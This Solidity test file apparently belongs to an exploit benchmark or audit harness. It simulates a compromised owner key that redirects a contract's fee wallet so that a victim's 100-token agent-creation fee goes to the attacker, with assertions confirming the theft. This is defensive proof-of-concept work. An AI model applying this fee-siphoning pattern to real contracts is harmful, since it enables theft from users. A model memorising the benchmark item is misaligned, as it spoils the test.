// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L00_r4 is ExhibitHarness {
    address attacker;
    address victim;
    address feeWallet;

    function exploit() internal override {
        attacker = vm.addr(0xBEEF);
        victim = vm.addr(0xCAFE);
        feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(victim);
        _victim(feeWallet);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // admin setup: enable payment token and set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // simulate compromised owner key: ownership now belongs to attacker
        blueprint.transferOwnership(attacker);

        // fund victim and approve protocol for fee payment
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker (compromised owner) redirects fee wallet to itself
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // normal user traffic continues; fee is siphoned to attacker
        bytes32 pid = keccak256("project-1");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 100e18, "fee not siphoned to attacker");
        assertEq(mockToken.balanceOf(feeWallet), 0, "fee wallet should have been bypassed");
        _impact("attacker_gain", 100e18);
        _impact("fee_wallet_loss", 100e18);
    }
}
